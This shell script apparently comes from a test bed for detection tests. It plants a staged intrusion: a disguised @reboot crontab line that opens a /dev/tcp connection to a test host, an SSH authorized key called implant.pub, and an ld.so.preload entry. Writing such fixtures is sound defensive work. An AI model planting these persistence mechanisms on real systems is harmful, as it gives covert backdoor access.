#!/bin/sh
# Test bed only: plant a fake intrusion for the runtime evidence e2e tests
# (testbed/e2e/evidence_test.go). Run as root by the target's entrypoint.
# Every piece is harmless: the preloaded library is the C library every
# program loads anyway, and the crontab is never run (no cron daemon).
set -eu

# Persistence: a user crontab, an authorized key and an ld.so.preload line.
if [ -d /etc/apt ]; then spool=/var/spool/cron/crontabs; else spool=/var/spool/cron; fi
mkdir -p "$spool"
printf '@reboot /tmp/.kworkerd -c "exec 3<>/dev/tcp/10.247.71.10/22"\n' > "$spool/svc-backup"
chown svc-backup "$spool/svc-backup"; chmod 0600 "$spool/svc-backup"

install -d -o svc-backup -m 0700 /home/svc-backup/.ssh
install -o svc-backup -m 0600 /usr/local/share/testbed/implant.pub /home/svc-backup/.ssh/authorized_keys

for lib in /lib/x86_64-linux-gnu/libc.so.6 /lib/aarch64-linux-gnu/libc.so.6 /lib64/libc.so.6 /usr/lib64/libc.so.6; do
  if [ -e "$lib" ]; then echo "$lib" > /etc/ld.so.preload; break; fi
done
